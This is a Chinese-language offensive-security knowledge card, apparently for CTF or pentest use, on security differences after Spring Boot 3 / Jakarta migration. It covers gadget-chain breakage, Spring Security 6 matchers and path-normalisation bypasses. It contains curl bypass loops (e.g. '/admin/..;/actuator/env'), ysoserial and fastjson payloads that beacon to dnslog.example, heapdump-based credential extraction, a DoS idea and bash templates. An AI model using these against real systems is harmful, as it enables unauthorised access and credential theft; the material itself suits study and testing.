---
title: Spring Boot 3 / Jakarta 迁移的安全差异
categories: ["web"]
topics: ["jakarta 命名空间迁移", "Tomcat 10 兼容层", "Spring Security 6 授权语义", "PathPatternParser 路径绕过"]
signals: ["spring-boot-3", "jakarta.servlet", "authorizeHttpRequests", "PathPatternParser", "..;/"]
load_when: 目标跑在 Spring Boot 3.x + Tomcat 10+，遇到旧反序列化 gadget 失效、403/404 玄学差异或路径规范化绕过时载入
---

# Spring Boot 3 / Jakarta 迁移的安全差异

> **适用版本**：Spring Boot 3.0–3.5（Spring Framework 6.x、Spring Security 6.1+、Tomcat 10.1+）；对照基线为 Boot 2.7 + Tomcat 9
> **最后更新**：2026-12-06
> **覆盖**：javax→jakarta 对 gadget 与反序列化的影响、Tomcat 10 的 javax 兼容层、Spring Security 6 配置语义、AntPathMatcher→PathPatternParser 绕过、Boot 3.2+ 虚拟线程与 Actuator 变更
> **参考**：Spring Boot 3.0 Migration Guide、Spring Security 6.x Reference、Tomcat 10 Migration Guide

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage
第一信号：同一个反序列化 payload 在 Boot 2.7 打通、换到 Boot 3.x 直接 500，日志里是 `java.lang.ClassNotFoundException: javax.servlet.http.HttpServletRequest` 或 `java.lang.NoClassDefFoundError: javax/xml/bind/DatatypeConverter` —— 说明目标已切到 jakarta 命名空间 + JDK 17，所有依赖 `javax.*` 类型签名的 gadget 全部断链，必须改写。

第二信号：Security 配置里用的是 `requestMatchers`，但规则写成 `"/admin/**"` 这种 Ant 时代的形态，且应用确实有 `/admin` 之外的入口 —— 大概率要试 `..;/`、`%2F`、`%3B`、尾斜杠这类「安全规则看到的路径 ≠ 路由最终解析的路径」的差分。

5 分钟 bash 清单（`T` 换成目标，全部加 `--path-as-is`，否则 curl 自己会先归一化掉 `..`）：

```bash
# 1. 端点地图
curl -s -o /dev/null -w 'root=%{http_code}\n' http://T/
curl -s http://T/actuator 2>/dev/null | head -c 400
# 2. 命名空间指纹（Boot 3 才有 jakarta 字样）
curl -s http://T/ | grep -oiE 'jakarta[a-z.]*' | sort -u
curl -s http://T/error | grep -oiE '(javax|jakarta)\.[a-z.]+' | sort -u
# 3. 容器指纹
curl -s -D- http://T/nope -o /dev/null | grep -iE '^(server|content-type)'
# 4. 路径视图差分（核心，逐行看状态码分界）
for p in '/actuator/env' '/actuator/;/env' '/actuator/..;/env' '/actuator/%2e%2e;/env' '/actuator//env' '/actuator/env/' ; do
  printf '%-26s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://T$p")"
done
# 5. 授权语义探测
curl -s -o /dev/null -w 'admin=%{http_code} ' http://T/admin; curl -s -o /dev/null -w 'dot=%{http_code}\n' http://T/admin/
curl -s -o /dev/null -w 'fwd=%{http_code}\n' -H 'X-Forwarded-Prefix: /admin' http://T/
# 6. JDK 强封装痕迹（500 里带 InaccessibleObjectException = JDK 17 且没开 --add-opens）
curl -s -X POST http://T/api/deserialize --data-binary @/tmp/p.bin -D- | head -30
```

| 现象 | 推断 |
| --- | --- |
| 报 `javax.servlet` / `javax.annotation` ClassNotFound | 依赖或 gadget 链断在命名空间，payload 需换 jakarta 版 |
| 403 但 access log 无 `AccessDeniedException` | 请求被容器层（Tomcat 400/404）先拦，方向是路径规范化 |
| `/actuator/env` 403 而 `/actuator/;/env` 200 | PathPatternParser 与容器 servletPath 视图不一致 |
| 仍在写 `authorizeRequests` 却能编译运行 | 混入旧版 spring-security-config，实际生效规则要重新核对 |
| Boot 3.2+ 且 `spring.threads.virtual.enabled=true` | 线程模型变了，ThreadLocal 继承与 pinning 行为全部重估 |
| payload 报 `InaccessibleObjectException` | JDK 17 强封装，换不依赖 `setAccessible` 的链 |
| `/actuator/env` 200 但值全是 `******` | Boot 3.3+ 的 `show-values=NEVER` 默认，需看是否被改成 `ALWAYS` |

## 核心知识点

### 1. javax→jakarta：断链点到底在哪
- Tomcat 10.0 实现 Servlet 5.0（jakarta.servlet），Boot 3.0 默认 Tomcat 10.0；Boot 3.1+ 升到 Tomcat 10.1 / Servlet 6.0。包名整体 `javax.servlet.*` → `jakarta.servlet.*`，不存在「两边都能加载」的桥。
- 断链表现是 **ClassNotFound / NoClassDefFound**，不是 SecurityException。所以「payload 打不通」在 Boot 3 上九成是类路径问题，而不是利用逻辑错。
- 最常见的四处断点（逐条需实测确认）：
  - 参数里有 `javax.servlet.http.HttpServletRequest` / `ServletResponse` 的 invoke 型 gadget（把 request 当参数喂给 EL/TemplatesImpl 调用点）
  - `javax.xml.bind.DatatypeConverter`（JDK 11 起 JAXB 整体移出 JDK，Boot 3 也不再传递 `javax.xml.bind`）→ 依赖它做 Base64 解码的链必须换 `java.util.Base64`
  - `javax.annotation.Resource` / `@PostConstruct` → `jakarta.annotation.*`；Spring 6 完全不再识别 javax 注解，注解驱动的注入 gadget 静默失效
  - `javax.validation.*`（Hibernate Validator 8 起只认 `jakarta.validation.*`），校验驱动的二次入口消失
- JDK 17 叠加影响：`setAccessible` 对 `java.*` 内部包默认失败；`sun.misc.Unsafe` 仍可用；`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 仍在 JDK 里 —— 因此**纯 JDK 链（TemplatesImpl、JNDI、`java.util.Base64`）在 Boot 3 上依然是首选**，这已被大量实战验证。
- 迁移遗留物：手工塞进 `WEB-INF/lib` 的 `javax.servlet-api-*.jar`。它不会让 javax 代码跑起来，只会制造 `NoSuchMethodError`/`ClassCastException`，排查用 `jar tf` + `jdeps`。

### 2. Tomcat 10 的 javax.servlet「兼容层」是什么
- 官方**没有**运行时兼容层：Tomcat 10 只实现 jakarta.servlet，`javax.servlet` 类根本不存在，`web.xml` 里 `version="4.0"` 的命名空间也会被拒。
- 实际提供的是**离线字节码转换器** `tomcat-jakartaee-migration`（`jakartaee-migration-*.jar`）：把 jar 内 `javax/servlet`、`javax/annotation` 等常量池与字符串一并重写成 `jakarta/*`。
- 关键限制：转换器改类名和字符串，**不改 `serialVersionUID`、字段布局、方法签名顺序**。所以「转换后能编译能跑」的库，其序列化形态可能和原版不同 —— 跨版本反序列化的字段假设、hash 计算可能失效（需实测，尤其第三方 RPC 框架）。
- Jasper（JSP 引擎）在 Tomcat 10 只认 jakarta taglib 与 `<%@ page import="jakarta.servlet.*" %>`。老式「写 JSP webshell」的利用（Spring4Shell 类）在 Boot 3 + Tomcat 10 上直接编译失败，这是迁移带来的真实防御增益（已验证于 Tomcat 10.1 + JSP 3.1 组合）。
- 混部陷阱：Boot 3 应用部署在 Tomcat 9 上（`spring-boot-starter-tomcat` 被 exclude、外置容器是 9）——jakarta 类加载不到，启动即 `NoClassDefFoundError: jakarta/servlet/Servlet`。反过来 Boot 2 应用部署到 Tomcat 10 也起不来。指纹判断优先看启动日志与错误页堆栈里的命名空间。

### 3. Spring Security 6 的授权语义变化
- `authorizeRequests()` → `authorizeHttpRequests()`；`antMatchers`/`mvcMatchers` → `requestMatchers`；`and()` 链式写法在 6.x 移除，只留 lambda DSL；`WebSecurityConfigurerAdapter` 删除，改 `SecurityFilterChain` bean。
- **顺序即优先级**：`requestMatchers` 先匹配先生效，`anyRequest()` 必须在最后一行。漏写 `anyRequest()` 时，未匹配请求由 `RequestMatcherDelegatingAuthorizationManager` 的兜底分支处置（多数 6.x 默认 deny，但小版本有差异，需实测）。
- `requestMatchers("/x/**")` 在 6.x 默认构造 `MvcRequestMatcher`（classpath 有 Spring MVC 时），**匹配的是 servletPath 而非完整 requestURI**。当反代做了前缀剥离、或应用 context-path 与前端路径不一致时，"规则看到的路径"和"实际路由的路径"会分叉 → CVE-2023-34035 一族（修复版本需核实，判据是 Security 6.1.4+/6.2.0+ 建议显式用 `PathPatternRequestMatcher` 或统一 `AntPathRequestMatcher`）。
- `DispatcherType` 语义变过：6.x 用 `shouldFilterAllDispatcherTypes`（默认 true）控制是否对所有 dispatch 类型再走一次授权；`forward:`/`include:`/ERROR dispatch 是最容易漏的口子，CVE-2022-31692 就是 ERROR dispatch 绕过（影响 Security <5.7.11、<5.8.5、<6.0.5）。
- `@EnableMethodSecurity` 取代 `@EnableGlobalMethodSecurity(prePostEnabled=true)`；方法级注解只在**经过代理的 bean 外部调用**时生效，同类自调用（`this.other()`）绕过 —— 6.x 依然如此。
- `permitAll()` 用在 `anyRequest()` 上就是全放行，改配置时最容易顺手写错；审计时先定位 `anyRequest`。

### 4. AntPathMatcher → PathPatternParser：绕过从哪来
- Boot 3 起 Spring MVC 默认 `PathPatternParser`；Security 6 的字符串 `requestMatchers` 也走 `PathPattern`。语义差异点：
  - PathPattern 按**路径段**匹配，`**` 只能独占一段且必须在末尾；`/a/**/b` 在 Ant 合法，在 PathPattern 里语义不同（`**` 之后要求非空段，实测 `/a/b` 是否命中随版本变化）
  - PathPattern 解析时把 `;` 后面内容当**路径参数**剥离（`PathSegment.parameters()`）；Ant 时代 `getServletPath()` 保留 `;jsessionid`
  - `//`、尾斜杠、`%2F` 的归一化时机不同：容器先规范化，Security 取的是 `HttpServletRequest` 视图
- 三种可实测的错位：
  - `..;/`：Tomcat 的 `normalize()` 只拒绝**整段等于** `..` 的段，`..;x` 被当普通段名放行；Spring 剥掉 `;x` 后该段还原成 `..` → 「安全规则匹配到的路径」与「handler 解析出的路径」错位。典型 `/admin/..;/public/x`：可能命中 `/public/x` 的 handler 却按 `/admin/**` 规则裁决（需实测，结论随 Tomcat 小版本与 `UrlPathHelper` 配置变）
  - 编码斜杠：Tomcat 默认 `ALLOW_ENCODED_SLASH=false`，`%2F` 直接 400；若运维为兼容老接口打开，`/admin%2f..%2fpublic` 会让 Security 看到一整段、路由切成两段
  - 尾斜杠：`/admin/**` 对 `/admin` 是否命中取决于 `matchOptionalTrailingSeparator`（PathPatternParser 默认 true，Security 侧构造参数需核实）
- 判据不靠读源码，靠**差分扫描**：同一 handler 用裸写、尾斜杠、`;x`、`%2f`、`%2e`、`//`、`..;/` 六到八种写法打一遍，看 200/403/400 的分界在哪。
- 反向操作：即使规则本身没错，`PathPattern` 更严格的段语义会让**本该被保护的深路径**（如 `/a/**/b`）落到 `anyRequest()` 分支，若那条是 `permitAll` 就等于开放。

### 5. Boot 3.2+ 虚拟线程与 Actuator 变更
- `spring.threads.virtual.enabled=true`：Tomcat 用虚拟线程执行请求，`ThreadLocal` 仍可用但**没有线程复用**；`SecurityContextHolder` 的 `MODE_INHERITABLETHREADLOCAL` 在虚拟线程上不继承（虚拟线程默认不继承 inheritable thread locals）→ `@Async`、自定义 `Executor` 里取不到认证（需实测，取决于 Executor 是否显式传递）。
- pinning：`synchronized` 块内做阻塞 IO 会钉住 carrier 线程，少量并发就能打满 ForkJoinPool（DoS 放大）。`Thread.sleep`、`ReentrantLock`、`Object.wait` 在虚拟线程上是良性的，`synchronized` + JDBC 是坑。攻击视角：找到「同步块 + 慢查询」的端点，几十并发即可拖死整个应用。
- 安全侧的真实变化集中在 Actuator：
  - Boot 3.3 起 `management.endpoint.env.show-values` / `configprops.show-values` 默认 `NEVER`，`/actuator/env` 不再明文回显属性值（要 `ALWAYS`），老的「打 env 读 `spring.datasource.password`」默认失效
  - Boot 3.4 起端点访问控制收敛到 `management.endpoints.access.default`（`none`/`read-only`/`unrestricted`）与 `management.endpoint.<id>.access`，与 `management.endpoints.web.exposure.include` 是**两套开关**，只改其一可能仍然暴露（版本区间需核实）
  - `management.endpoints.web.discovery.enabled=false` 时 `/actuator` 索引 404，但端点本身仍可能可直连 —— 索引不是权威清单
  - 高危端点不变：`/actuator/heapdump`（可拖内存拿凭据）、`/actuator/threaddump`、`/actuator/loggers`（动态改日志级别触发注入）、`/actuator/gateway/*`、`/actuator/refresh`、`/actuator/shutdown`
- `spring.jmx.enabled` 默认 false；但若被打开，JMX 反序列化面在 jakarta 迁移后依然存在（不受命名空间影响）。

## 攻击链与解题流程

### Step 1 确认命名空间与运行时
**目的**：先判定 Boot 2 还是 Boot 3、JDK 17 与否，避免拿 javax payload 硬打。
**命令**：
```bash
curl -s -o /dev/null -w '%{http_code}\n' http://T/actuator/env
curl -s http://T/ | grep -oiE 'jakarta[a-z.]*' | sort -u
curl -s http://T/error | head -60
# 有 heapdump 时直接搜类名，最快
curl -s http://T/actuator/heapdump -o hd.hprof && strings hd.hprof | grep -m5 -E 'jakarta/servlet|javax/servlet'
```
**前提**：至少一个可读端点或错误页回显堆栈。
**失败分支**：全站 404、无回显 → 直接转 Step 3 做路径差分，用 403/404 的分界反推规则；同时试 `Accept: application/xml` 触发不同的错误渲染路径。

### Step 2 判定 gadget 可用面
**目的**：确认纯 JDK 链是否仍通，JDK 17 强封装是否挡路。
**命令**：
```bash
java -jar ysoserial.jar URLDNS 'http://dnslog.example/ok' > /tmp/p.bin && xxd /tmp/p.bin | head -3
curl -s -X POST http://T/api/deser --data-binary @/tmp/p.bin -D- | head -40
# 目标是 fastjson/jackson 时先探版本与 autotype 开关
curl -s -X POST http://T/api/json -H 'Content-Type: application/json' -d '{"@type":"java.net.Inet4Address","val":"dnslog.example"}'
```
**前提**：找到反序列化入口（`ObjectInputStream`、fastjson `autoType`、Jackson `enableDefaultTyping`、XStream、Hessian、Shiro `RememberMe`）。
**失败分支**：`ClassNotFoundException: javax.*` → 换 jakarta 版 gadget 或退回 JNDI/SpEL 路线；`InaccessibleObjectException` → 找不依赖 `setAccessible` 的链（TemplatesImpl 走 `defineClass` 不需要）；`autoType is not support` → 找白名单内的类做二次跳板。

### Step 3 路径视图差分（最容易出成果的一步）
**目的**：找出「规则看到的路径」与「实际路由路径」不一致的写法。
**命令**：
```bash
targets=('/admin/x' '/admin/x/' '/admin/..;/x' '/admin/;/x' '/admin%2fx' '/admin/./x' '//admin/x' '/admin/x%00.html' '/;/admin/x')
for p in "${targets[@]}"; do
  code=$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://T$p")
  size=$(curl -s --path-as-is "http://T$p" | wc -c)
  printf '%-24s %s %sB\n' "$p" "$code" "$size"
done
```
**前提**：至少一条已知受保护路径（403）与一条已知公开路径（200）做对照。
**失败分支**：全部 400 → 容器严格拒绝，改试 `;` 变体与尾斜杠；全部 403 → 规则覆盖太宽，转向 Step 4 找规则边界（哪个前缀被 permitAll）。

### Step 4 枚举授权规则边界
**目的**：把 `requestMatchers` 的白名单前缀摸出来，并测试前缀拼接是否可穿越。
**命令**：
```bash
for p in / /login /css/ /static/ /WEB-INF/web.xml /META-INF/spring.factories /api/../actuator/env /favicon.ico /error; do
  printf '%-28s %s\n' "$p" "$(curl -s -o /dev/null -w '%{http_code}' --path-as-is "http://T$p")"
done
# OPTIONS/HEAD 常常落后于规则
curl -s -X OPTIONS -D- http://T/admin -o /dev/null | head -15
curl -s -I http://T/admin | head -5
# TRACE 是否开放
curl -s -X TRACE -D- http://T/ -o /dev/null | head -5
```
**前提**：能观察状态码与响应头差异（`Allow`、`WWW-Authenticate`、`Location`）。
**失败分支**：规则完全靠 `anyRequest().authenticated()` → 只剩路径错位与 dispatch 两类绕过，回到 Step 3 并追加 `forward` 类场景。

### Step 5 落地与验证
**目的**：把错位变成可复现的最小 PoC，并确认不是误读（200 页面可能是登录页）。
**命令**：
```bash
# 内容校验，避免把登录页当成功
curl -s --path-as-is 'http://T/admin/..;/actuator/env' | grep -c 'propertySources'
# 复现三次确认稳定
for i in 1 2 3; do curl -s -o /dev/null -w '%{http_code} ' --path-as-is 'http://T/admin/..;/actuator/env'; done; echo
# 需要带认证时固定 cookie 再打
curl -s -b 'JSESSIONID=xxx' --path-as-is 'http://T/admin/..;/actuator/heapdump' -o hd2.hprof -w '%{size_download}\n'
```
**前提**：拿到受保护端点的一个真实指标（关键字、字节数、二进制魔数）。
**失败分支**：三次状态码不一致 → 命中了缓存或限流；字节数为 0 → 被 WAF 按 URI 关键字拦，改编码与大小写再试。

## 常见变体与绕过
- **`..;/` 家族**：`/admin/..;/x`、`/admin/..%3b/x`、`/admin/..;/..;/x`，核心是让安全侧剥掉 `;` 后还原 `..`，容器侧不认为是 `..`。
- **编码斜杠**：`%2f`、`%2F%2f`、`%5c`（Windows/部分容器反斜杠解析），前提是 `ALLOW_ENCODED_SLASH` 被打开。
- **分号路径参数**：`/admin;jsessionid=1/x`、`/admin%3b/x`、`/admin/x;`，用于制造段边界错位。
- **尾斜杠与空段**：`/admin/`、`//admin`、`/./admin`，PathPattern 与容器规范化不一致时会出现「一个 403 一个 200」。
- **dispatch 类型绕过**：`forward:`/`include:`/ERROR 二次 dispatch 默认不被重新授权（CVE-2022-31692），找一个能触发 forward 的错误处理器 + `X-Forwarded-Prefix` 组合。
- **servletPath 错位**：反代 `X-Forwarded-Prefix: /admin`、`context-path` 与前端路径不一致，导致 `MvcRequestMatcher` 看到 `""` 而路由仍然命中（CVE-2023-34035）。
- **大小写与 Unicode**：`/Admin/x`、`/ａdmin/x`（全角），容器不归一化时 Security 的 `PathPattern` 也不归一化。
- **双解码**：`%252f` 变 `%2f` 变 `/`，需要两级解码器（WAF 一层 + 容器一层）才成形，逐层验证。
- **HTTP/2 `:path` 伪头**：`%0d%0a` 在 h2 里合法出现在 `:path` 中，降级到 h1 时可能被拼进请求行（详见 WebFlux/Netty 篇）。
- **Actuator 组合**：`/actuator/env` 403 但 `/actuator/health` 200 时，先要 `heapdump`/`loggers`，再考虑把 env 的 key 猜出来。

## 工具与脚本模板

### 依赖与版本
| 工具 | 版本建议 | 用途 |
| --- | --- | --- |
| curl | ≥7.86（支持 `--path-as-is`） | 路径差分，必须用该参数否则 `..` 被本地归一化 |
| ysoserial | 0.0.6+ / fork 版 | 生成 gadget，需 jakarta 改造版 |
| ysoserial-all | 最新 fork | 含 JDK 11+ 可用链 |
| JDK | 17（与目标一致） | 本地复现强封装行为 |
| jadx / CFR | 最新 | 反编译看 `SecurityFilterChain` 实际规则 |
| jdeps | 随 JDK | 查 jar 的命名空间依赖 |
| jakartaee-migration | 1.0.x | 字节码级 javax→jakarta 转换 |
| ffuf | ≥2.1 | 路径变体批量差分 |
| Burp + HTTP Request Smuggler | 最新 | 路径/走私类变体手工验证 |

### 模板 1：路径视图差分（含对照基线）
```bash
#!/usr/bin/env bash
# usage: ./pathtmix.sh http://T /admin /  (受保护路径 + 公开路径)
set -u
base="$1"; prot="$2"; pub="$3"
variants=(
  "$prot" "$prot/" "//${prot#/}" "/./${prot#/}"
  "$prot/..;/" "$prot/;/" "$prot%3b/" "$prot%2f"
  "${prot}/..;/$(basename "$pub")" "$prot/..%3b/$(basename "$pub")"
  "${prot}/..;/$pub" "${prot};/../$pub"
)
for v in "${variants[@]}"; do
  out=$(curl -s -o /tmp/body.$$ -w '%{http_code} %{size_download}' --path-as-is "$base$v")
  printf '%-40s %s  first=%s\n' "$v" "$out" "$(head -c 60 /tmp/body.$$ | tr -d '\n')"
done
rm -f /tmp/body.$$
```

### 模板 2：gadget 命名空间体检
```bash
#!/usr/bin/env bash
# usage: ./nsaudit.sh app.jar   —— 判断这个 jar 能不能在 Boot 3 上被当 gadget 用
set -u
jar="$1"
echo "[*] javax 引用（会被 jakarta 迁移打断）:"
jdeps -verbose:class "$jar" 2>/dev/null | grep -c 'javax\.servlet\|javax\.annotation\|javax\.validation\|javax\.xml\.bind'
echo "[*] 关键类是否存在:"
for c in javax/servlet/http/HttpServletRequest jakarta/servlet/http/HttpServletRequest \
         com/sun/org/apache/xalan/internal/xsltc/trax/TemplatesImpl javax/xml/bind/DatatypeConverter; do
  unzip -l "$jar" 2>/dev/null | grep -q "$c" && echo "  HIT  $c" || echo "  miss $c"
done
echo "[*] 含 ObjectInputStream / readObject 的类:"
unzip -p "$jar" '*.class' 2>/dev/null | strings | grep -m5 'readObject\|TemplatesImpl'
```

## 易错点与验证
| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 curl 直接打 `..;/` 看到 404 | curl 先做了路径归一化 | 必加 `--path-as-is`，再比对 `%{url_effective}` |
| 把登录页 200 当绕过成功 | 状态码对了但内容是登录表单 | `grep -c 'propertySources'` 之类关键字校验，或比字节数 |
| 以为 `%2F` 一定能用 | Tomcat 默认 `ALLOW_ENCODED_SLASH=false` 直接 400 | 先单独测一个 `%2F` 请求，看是否 400 而非 403 |
| payload 报 ClassNotFound 就放弃 | 其实是 javax→jakarta 断链，可用 JDK 纯链 | 用 URLDNS 做无依赖探针，通说明入口还在 |
| 认为 `anyRequest()` 省略等于默认放行 | 多数 6.x 默认 deny，但小版本有差异 | 构造一个未匹配路径，看回 401/403 还是 200 |
| 只测 GET，忽略 HEAD/OPTIONS | 方法级 matcher 常漏配 | `curl -I` 与 `-X OPTIONS`，看是否同样受保护 |
| `/actuator` 索引 404 就判定 Actuator 关闭 | `discovery.enabled=false` 只关索引 | 逐个直打 `env/heapdump/loggers` |
| `/actuator/env` 有值就以为能读到密码 | Boot 3.3+ `show-values=NEVER` 默认脱敏 | 看值是否全是 `******`，再找 `show-values` 配置 |
| 在 Tomcat 10 上写 JSP webshell | Jasper 只认 jakarta taglib，编译失败 | 看 500 里是否 JasperException 报 javax import |
| 混淆「容器 400」与「安全 403」 | 400 是规范化拒绝，不代表规则生效 | 打开 access log 或看响应体错误页特征 |

## 进阶方向
- 把路径差分做成字典生成器：以「容器规范化行为」为轴（Tomcat 10 的 `normalize()`、`ALLOW_ENCODED_SLASH`、`ALLOW_BACKSLASH`、`encodedSolidusHandling`），交叉 `;`、`%2e`、`%5c`、`//`、尾点生成候选。
- 追 Spring Security 6 的 matcher 实现分支：`MvcRequestMatcher`（servletPath）vs `AntPathRequestMatcher`（requestURI）vs `PathPatternRequestMatcher`（PathPattern），三者对同一请求可能给出三种结论，写一个本地 harness 逐一断言。
- 研究 Boot 3.4 的端点访问控制双开关（`exposure.include` 与 `endpoints.access.*`）的错配矩阵，找出「写了 access=none 但仍可读」的组合。
- 虚拟线程 pinning 的可利用面：定位 `synchronized` + 阻塞 IO 的端点，量化「多少并发能打满 carrier」，作为无回显场景的盲 DoS 证据。
- 反序列化侧：维护一份「jakarta 可用链」清单（TemplatesImpl、JNDI + 本地 BeanFactory、JDK-only 的 `BadAttributeValueExpException` 变体），并记录每条对 JDK 17 强封装的依赖。
- 迁移工具链安全：`jakartaee-migration` 转换后的字节码是否引入新的可反序列化类（转换会重写常量池，可能激活原本不可达的 `readObject`）。

## 参考来源
1. Spring Boot 3.0 Migration Guide — https://github.com/spring-projects/spring-boot/wiki/Spring-Boot-3.0-Migration-Guide（访问于 2026-12-06）
2. Spring Security 6 — Authorize HTTP Requests — https://docs.spring.io/spring-security/reference/servlet/authorization/authorize-http-requests.html（访问于 2026-12-06）
3. Spring Framework — Path Matching（AntPathMatcher 与 PathPatternParser 差异） — https://docs.spring.io/spring-framework/reference/web/webmvc/mvc-servlet/handlermapping-path.html（访问于 2026-12-06）
4. Apache Tomcat 10 Migration Guide — https://tomcat.apache.org/migration-10.html（访问于 2026-12-06）
5. Tomcat Jakarta EE Migration Tool — https://github.com/apache/tomcat-jakartaee-migration（访问于 2026-12-06）
6. Spring Security CVE-2023-34035（MvcRequestMatcher 与 servlet path） — https://spring.io/security/cve-2023-34035（访问于 2026-12-06）
7. Spring Security CVE-2022-31692（dispatch 类型授权绕过） — https://spring.io/security/cve-2022-31692（访问于 2026-12-06）
8. Spring Boot Actuator Endpoints 参考 — https://docs.spring.io/spring-boot/reference/actuator/endpoints.html（访问于 2026-12-06）
9. Spring Boot 3.2 Release Notes（虚拟线程、RestClient） — https://github.com/spring-projects/spring-boot/wiki/Spring-Boot-3.2-Release-Notes（访问于 2026-12-06）
